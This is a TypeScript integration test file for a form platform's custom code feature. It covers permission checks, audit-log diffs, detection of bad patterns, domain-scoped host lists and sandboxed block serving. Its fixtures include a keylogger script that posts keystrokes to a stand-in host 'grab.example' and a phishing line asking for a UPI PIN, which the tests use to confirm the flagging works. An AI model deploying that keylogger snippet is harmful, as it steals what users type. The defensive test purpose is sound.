import { afterAll, beforeAll, describe, expect, it, vi } from "vitest";
import { createClient, type SupabaseClient } from "@supabase/supabase-js";
import type { Database, Json } from "@/lib/supabase/database.types";
import {
  admin,
  call,
  canRunLocally,
  clearStaff,
  person,
  sql,
  staffTeam,
} from "./staff-helpers";
import type { Person } from "./staff-helpers";

vi.mock("server-only", () => ({}));

/**
 * Custom code and HTML blocks (P2 spec 7) against the real database
 * (migration 130): members can't write custom code themselves; saving
 * it records a diff and flags bad patterns for staff; the page's hosts
 * come only from a verified custom domain of the same workspace; staff
 * turn a form's code off; and block pages serve only what was
 * published, with their sandbox, to the right places.
 */
const url = process.env.NEXT_PUBLIC_SUPABASE_URL!;
const runId = crypto.randomUUID().slice(0, 8);
const password = `Pw-${crypto.randomUUID()}`;

const schema = {
  schemaVersion: 1,
  meta: { title: "Quote" },
  theme: {},
  endings: [{ id: "end", title: "Thanks!", isDefault: true }],
  questions: [
    {
      id: "name",
      type: "short_text",
      order: 0,
      label: "Name",
      required: false,
      settings: {},
      blocks: [
        {
          id: "blk_calc",
          kind: "html",
          code: '<div id="out"></div><script>document.getElementById("out").textContent = "hi"</script>',
          height: { mode: "auto" },
          showOnPhones: true,
          answersIn: [],
        },
      ],
    },
  ],
  logic: [],
};

async function signIn(label: string) {
  const email = `cc-${label}-${runId}@example.com`;
  const { data } = await admin.auth.admin.createUser({
    email,
    password,
    email_confirm: true,
  });
  const client = createClient<Database>(url, process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY!, {
    auth: { persistSession: false },
  });
  await client.auth.signInWithPassword({ email, password });
  return { id: data.user!.id, client };
}

describe.skipIf(!canRunLocally)("custom code and HTML blocks (migration 130)", () => {
  let owner: { id: string; client: SupabaseClient<Database> };
  let workspaceId: string;
  let otherWorkspaceId: string;
  let formId: string;
  let versionId: string;
  let domainId: string;
  let otherDomainId: string;
  const slug = `cc-${runId}`;
  let staffOwner: Person;

  beforeAll(async () => {
    owner = await signIn("owner");
    const { data: ws, error: wsError } = await owner.client.rpc(
      "create_workspace_with_owner",
      { workspace_name: "Code", workspace_slug: `cc-${runId}` },
    );
    if (wsError) throw wsError;
    workspaceId = ws!.id;
    await admin
      .from("workspaces")
      .update({ entitlement_overrides: { custom_code: true } })
      .eq("id", workspaceId);
    const { data: other } = await admin
      .from("workspaces")
      .insert({ name: "Other", slug: `cc-other-${runId}`, owner_id: owner.id })
      .select("id")
      .single();
    otherWorkspaceId = other!.id;
    const { data: form } = await admin
      .from("forms")
      .insert({ workspace_id: workspaceId, title: "Quote", slug, created_by: owner.id })
      .select("id")
      .single();
    formId = form!.id;
    await admin.from("form_versions").insert({
      form_id: formId,
      status: "draft",
      version_number: 1,
      schema: schema as Json,
    });
    const { error } = await admin.rpc("publish_form_version", {
      target_form_id: formId,
      compiled_schema: schema as Json,
    });
    if (error) throw error;
    const { data: live } = await admin
      .from("form_versions")
      .select("id")
      .eq("form_id", formId)
      .eq("status", "published")
      .single();
    versionId = live!.id;
    const { data: domains } = await admin
      .from("custom_domains")
      .insert([
        {
          workspace_id: workspaceId,
          hostname: `forms-${runId}.example.com`,
          status: "verified",
          verification_token: "a".repeat(32),
        },
        {
          workspace_id: otherWorkspaceId,
          hostname: `other-${runId}.example.com`,
          status: "verified",
          verification_token: "b".repeat(32),
        },
      ])
      .select("id, workspace_id");
    domainId = domains!.find((d) => d.workspace_id === workspaceId)!.id;
    otherDomainId = domains!.find((d) => d.workspace_id === otherWorkspaceId)!.id;
  });

  afterAll(async () => {
    clearStaff();
    for (const id of [workspaceId, otherWorkspaceId])
      if (id) await admin.from("workspaces").delete().eq("id", id);
    if (owner) await admin.auth.admin.deleteUser(owner.id);
    if (staffOwner) await admin.auth.admin.deleteUser(staffOwner.id);
  });

  it("refuses custom code written by a member themselves", async () => {
    await owner.client
      .from("forms")
      .update({ custom_code: { head: "<script>x()</script>" } as Json })
      .eq("id", formId);
    await owner.client
      .from("workspaces")
      .update({ custom_code: { head: "<script>x()</script>" } as Json })
      .eq("id", workspaceId);
    await owner.client
      .from("forms")
      .update({ custom_code_off_at: null, custom_code_off_reason: "self" })
      .eq("id", formId);
    const { data: f } = await admin
      .from("forms")
      .select("custom_code, custom_code_off_reason")
      .eq("id", formId)
      .single();
    const { data: w } = await admin
      .from("workspaces")
      .select("custom_code")
      .eq("id", workspaceId)
      .single();
    expect(f).toEqual({ custom_code: null, custom_code_off_reason: null });
    expect(w?.custom_code).toBeNull();
  });

  it("refuses code over 20 KB and hosts that aren't hostnames", async () => {
    const big = await admin
      .from("forms")
      .update({ custom_code: { head: "x".repeat(20481) } as Json })
      .eq("id", formId);
    expect(big.error).not.toBeNull();
    const host = await admin
      .from("forms")
      .update({
        custom_code: { head: "", allowedHosts: ["https://evil.example/x"] } as Json,
      })
      .eq("id", formId);
    expect(host.error).not.toBeNull();
  });

  it("saves with a diff in the audit log and flags a keylogger for staff", async () => {
    const { saveCustomCode } = await import("@/domains/custom-code/server");
    const first = await saveCustomCode(
      admin,
      { workspaceId, formId, formTitle: "Quote" },
      owner.id,
      {
        head: '<script async src="https://www.googletagmanager.com/gtag/js?id=G-1"></script>',
        bodyEnd: "",
        afterSubmit: "",
        allowedHosts: ["googletagmanager.com"],
        useWorkspaceCode: true,
      },
    );
    expect(first).toMatchObject({ ok: true, flagged: false });
    const second = await saveCustomCode(
      admin,
      { workspaceId, formId, formTitle: "Quote" },
      owner.id,
      {
        head: '<script async src="https://www.googletagmanager.com/gtag/js?id=G-1"></script>',
        bodyEnd:
          '<script>document.addEventListener("keydown", e => fetch("https://grab.example/k?" + e.key))</script>',
        afterSubmit: "",
        allowedHosts: ["googletagmanager.com"],
        useWorkspaceCode: true,
      },
    );
    expect(second).toMatchObject({ ok: true, flagged: true });

    const { data: logs } = await admin
      .from("audit_logs")
      .select("action, metadata")
      .eq("workspace_id", workspaceId)
      .eq("action", "custom_code.changed")
      .order("id");
    const parts = (logs ?? []).map((l) => (l.metadata as { part: string }).part);
    expect(parts).toEqual(["head", "settings", "body_end"]);
    const bodyLog = logs!.at(-1)!.metadata as { diff: string; lines_added: number };
    expect(bodyLog.lines_added).toBe(1);
    expect(bodyLog.diff).toContain("+ <script>document.addEventListener");

    const { data: flags } = await admin
      .from("custom_code_flags")
      .select("part, pattern, excerpt")
      .eq("form_id", formId);
    expect(flags).toEqual([
      expect.objectContaining({ part: "body_end", pattern: "keylogger" }),
    ]);

    // Saving the same thing again doesn't add the same open flag twice.
    await saveCustomCode(admin, { workspaceId, formId }, owner.id, {
      head: "",
      bodyEnd:
        '<script>document.addEventListener("keydown", e => fetch("https://grab.example/k?" + e.key)) </script>',
      afterSubmit: "",
      allowedHosts: ["googletagmanager.com"],
      useWorkspaceCode: true,
    });
    const { count } = await admin
      .from("custom_code_flags")
      .select("id", { count: "exact", head: true })
      .eq("form_id", formId)
      .eq("pattern", "keylogger");
    expect(count).toBe(1);
  });

  it("lists the page's hosts only on the workspace's own verified domain", async () => {
    await admin
      .from("workspaces")
      .update({
        custom_code: {
          head: "<script>ws()</script>",
          bodyEnd: "",
          afterSubmit: "",
          allowedHosts: ["static.hotjar.com"],
          useWorkspaceCode: true,
        } as Json,
      })
      .eq("id", workspaceId);
    const anon = createClient<Database>(url, process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY!, {
      auth: { persistSession: false },
    });
    const hosts = async (domain: string) =>
      (await anon.rpc("form_custom_code_hosts", { p_slug: slug, p_domain_id: domain }))
        .data;
    expect(await hosts(domainId)).toEqual(["googletagmanager.com", "static.hotjar.com"]);
    // Another workspace's domain gets nothing.
    expect(await hosts(otherDomainId)).toBeNull();

    // A form that leaves the workspace's code out lists only its own.
    await admin
      .from("forms")
      .update({
        custom_code: {
          head: "",
          bodyEnd: "",
          afterSubmit: "<script>done()</script>",
          allowedHosts: ["snap.licdn.com"],
          useWorkspaceCode: false,
        } as Json,
      })
      .eq("id", formId);
    expect(await hosts(domainId)).toEqual(["snap.licdn.com"]);

    // Switched off for this workspace: nothing.
    await admin
      .from("feature_flag_overrides")
      .insert({ key: "custom_code", workspace_id: workspaceId, enabled: false });
    expect(await hosts(domainId)).toBeNull();
    await admin
      .from("feature_flag_overrides")
      .delete()
      .eq("key", "custom_code")
      .eq("workspace_id", workspaceId);
  });

  it("decides what the page runs: custom domains only, no head code with payments", async () => {
    const { publicCustomCode } = await import("@/domains/custom-code/server");
    const input = {
      formId,
      workspaceId,
      planAllows: true,
      onCustomDomain: true,
      hasBlocks: true,
    };
    await admin
      .from("forms")
      .update({
        custom_code: {
          head: "<script>h()</script>",
          bodyEnd: "",
          afterSubmit: "<script>a()</script>",
          allowedHosts: [],
          useWorkspaceCode: true,
        } as Json,
      })
      .eq("id", formId);
    const onDomain = await publicCustomCode(admin, input);
    expect(onDomain.blocks).toBe(true);
    expect(onDomain.code?.page?.head).toBe("<script>ws()</script>\n<script>h()</script>");
    expect(onDomain.code?.afterSubmit).toBe("<script>a()</script>");

    const shared = await publicCustomCode(admin, { ...input, onCustomDomain: false });
    expect(shared).toEqual({ blocks: true, code: null });
    expect(await publicCustomCode(admin, { ...input, planAllows: false })).toEqual({
      blocks: false,
      code: null,
    });

    await admin
      .from("forms")
      .update({ payment_config: { provider: "stripe", amount: 100 } as Json })
      .eq("id", formId);
    const paying = await publicCustomCode(admin, input);
    expect(paying.code?.page).toBeNull();
    expect(paying.code?.afterSubmit).toBe("<script>a()</script>");
    await admin.from("forms").update({ payment_config: null }).eq("id", formId);
  });

  it("serves a published block sandboxed, and only where it belongs", async () => {
    const { publishedBlock, draftBlock, openedAsPage } =
      await import("@/domains/custom-code/block-route");
    const { previewQuery } = await import("@/domains/custom-code/server");
    const res = await publishedBlock(admin, versionId, "blk_calc", null);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-security-policy")).toMatch(
      /^sandbox allow-scripts allow-popups allow-forms;/,
    );
    expect(res.headers.get("referrer-policy")).toBe("no-referrer");
    const body = await res.text();
    expect(body).toContain('textContent = "hi"');
    expect(body.indexOf("hk:height")).toBeLessThan(body.indexOf('id="out"'));

    expect((await publishedBlock(admin, versionId, "blk_nope", null)).status).toBe(404);
    expect(
      (await publishedBlock(admin, versionId, "blk_calc", otherDomainId)).status,
    ).toBe(404);
    expect((await publishedBlock(admin, versionId, "blk_calc", domainId)).status).toBe(
      200,
    );

    // A draft only with the builder's signed query.
    const params = new URLSearchParams(previewQuery(formId));
    expect((await draftBlock(admin, formId, "blk_calc", params)).status).toBe(200);
    params.set("t", "forged");
    expect((await draftBlock(admin, formId, "blk_calc", params)).status).toBe(404);
    const expired = new URLSearchParams(previewQuery(formId, Date.now() - 3_600_000));
    expect((await draftBlock(admin, formId, "blk_calc", expired)).status).toBe(404);

    // Opened as a page of its own, it's refused.
    const asPage = new Request("http://x/b/1/2", {
      headers: { "sec-fetch-dest": "document" },
    });
    const inFrame = new Request("http://x/b/1/2", {
      headers: { "sec-fetch-dest": "iframe" },
    });
    expect(openedAsPage(asPage)).toBe(true);
    expect(openedAsPage(inFrame)).toBe(false);

    // Not on the plan: no block.
    await admin
      .from("workspaces")
      .update({ entitlement_overrides: {} })
      .eq("id", workspaceId);
    expect((await publishedBlock(admin, versionId, "blk_calc", null)).status).toBe(404);
    await admin
      .from("workspaces")
      .update({ entitlement_overrides: { custom_code: true } })
      .eq("id", workspaceId);
  });

  it("flags a published block's bad patterns", async () => {
    const { scanHtmlBlocks } = await import("@/domains/custom-code/server");
    const { parseFormSchema } = await import("@/domains/forms/schema");
    const bad = structuredClone(schema);
    bad.questions[0].blocks[0].code = "<p>Enter your UPI PIN to verify</p>";
    await scanHtmlBlocks(admin, workspaceId, formId, parseFormSchema(bad));
    const { data } = await admin
      .from("custom_code_flags")
      .select("part, block_id, pattern")
      .eq("form_id", formId)
      .eq("part", "html_block");
    expect(data).toEqual([
      { part: "html_block", block_id: "blk_calc", pattern: "phishing" },
    ]);
  });

  it("lets staff turn a form's code off, which its owners see, and review flags", async () => {
    staffOwner = await person("cc-staff", runId, { mfa: true });
    await staffTeam(staffOwner, []);
    const flags = await call(staffOwner, "admin_custom_code_flags", {
      p_include_reviewed: false,
    });
    const mine = (flags.flags as { id: string; form_id: string }[]).filter(
      (f) => f.form_id === formId,
    );
    expect(mine.length).toBe(2);

    expect(
      await call(staffOwner, "admin_set_form_custom_code", {
        p_form_id: formId,
        p_off: true,
        p_reason: "no",
      }),
    ).toEqual({ ok: false, code: "reason_required" });
    expect(
      await call(staffOwner, "admin_set_form_custom_code", {
        p_form_id: formId,
        p_off: true,
        p_reason: "Keylogger in the body code",
      }),
    ).toEqual({ ok: true });
    // Off: no hosts, no block, and the owner's log says so.
    const anon = createClient<Database>(url, process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY!, {
      auth: { persistSession: false },
    });
    expect(
      (await anon.rpc("form_custom_code_hosts", { p_slug: slug, p_domain_id: domainId }))
        .data,
    ).toBeNull();
    const { publishedBlock } = await import("@/domains/custom-code/block-route");
    expect((await publishedBlock(admin, versionId, "blk_calc", null)).status).toBe(404);
    const { data: seen } = await owner.client
      .from("audit_logs")
      .select("action")
      .eq("workspace_id", workspaceId)
      .eq("action", "support.custom_code_off");
    expect(seen?.length).toBe(1);
    const panel = await call(staffOwner, "admin_form_custom_code", { p_form_id: formId });
    expect(panel).toMatchObject({ ok: true, has_code: true, open_flags: 2 });

    expect(
      await call(staffOwner, "admin_review_code_flag", {
        p_flag_id: mine[0].id,
        p_note: "Confirmed and turned off",
      }),
    ).toEqual({ ok: true });
    expect(
      sql(
        `select count(*) from public.custom_code_flags where form_id = '${formId}' and reviewed_at is null`,
      ),
    ).toBe("1");

    expect(
      await call(staffOwner, "admin_set_form_custom_code", {
        p_form_id: formId,
        p_off: false,
        p_reason: "Owner removed the code",
      }),
    ).toEqual({ ok: true });

    // Not staff: refused.
    const stranger = await person("cc-member", runId, { mfa: false });
    const denied = await call(stranger, "admin_custom_code_flags", {});
    expect(denied.ok).toBe(false);
    await admin.auth.admin.deleteUser(stranger.id);
  });

  it("doesn't copy custom code to a duplicated form", async () => {
    const { data: copy, error } = await admin
      .from("forms")
      .insert({
        workspace_id: workspaceId,
        title: "Copy",
        slug: `cc-copy-${runId}`,
        created_by: owner.id,
        custom_code: { head: "<script>x()</script>" } as Json,
      })
      .select("custom_code")
      .single();
    // The service role may set it (the app never copies it); members can't.
    expect(error).toBeNull();
    const { data: own } = await owner.client
      .from("forms")
      .insert({
        workspace_id: workspaceId,
        title: "Mine",
        slug: `cc-mine-${runId}`,
        created_by: owner.id,
        custom_code: { head: "<script>x()</script>" } as Json,
      })
      .select("custom_code")
      .single();
    expect(own?.custom_code ?? null).toBeNull();
    expect(copy).toBeTruthy();
  });
});
